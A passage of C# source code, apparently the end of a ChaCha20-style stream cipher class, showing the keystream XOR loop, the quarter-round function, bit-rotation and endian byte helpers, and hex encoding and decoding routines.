            int n = src.Length - off;
            if (n > 64) n = 64;
            for (int i = 0; i < n; i++) dst[off + i] = (byte)(src[off + i] ^ block[i]);
        }
        return dst;
    }

    private static void QR(uint[] w, int a, int b, int c, int d)
    {
        unchecked
        {
            w[a] += w[b]; w[d] = Rotl32(w[d] ^ w[a], 16);
            w[c] += w[d]; w[b] = Rotl32(w[b] ^ w[c], 12);
            w[a] += w[b]; w[d] = Rotl32(w[d] ^ w[a], 8);
            w[c] += w[d]; w[b] = Rotl32(w[b] ^ w[c], 7);
        }
    }

    private static uint Rotl32(uint x, int n) { return (x << n) | (x >> (32 - n)); }

    private static uint ReadBE32(byte[] b, int off)
    {
        return ((uint)b[off] << 24) | ((uint)b[off + 1] << 16)
            | ((uint)b[off + 2] << 8) | b[off + 3];
    }

    private static void WriteBE32(byte[] b, int off, uint v)
    {
        b[off] = (byte)(v >> 24);     b[off + 1] = (byte)(v >> 16);
        b[off + 2] = (byte)(v >> 8);  b[off + 3] = (byte)v;
    }

    private static uint ReadLE32(byte[] b, int off)
    {
        return b[off] | ((uint)b[off + 1] << 8)
            | ((uint)b[off + 2] << 16) | ((uint)b[off + 3] << 24);
    }

    private static void WriteLE32(byte[] b, int off, uint v)
    {
        b[off] = (byte)v;             b[off + 1] = (byte)(v >> 8);
        b[off + 2] = (byte)(v >> 16); b[off + 3] = (byte)(v >> 24);
    }

    private static string HexEncode(byte[] b)
    {
        StringBuilder sb = new StringBuilder(b.Length * 2);
        for (int i = 0; i < b.Length; i++) sb.Append(b[i].ToString("x2"));
        return sb.ToString();
    }

    private static byte[] HexDecode(string s)
    {
        int len = s.Length / 2;
        byte[] outBytes = new byte[len];
        for (int i = 0; i < len; i++)
        {
            outBytes[i] = Convert.ToByte(s.Substring(i * 2, 2), 16);
        }
        return outBytes;
    }
}
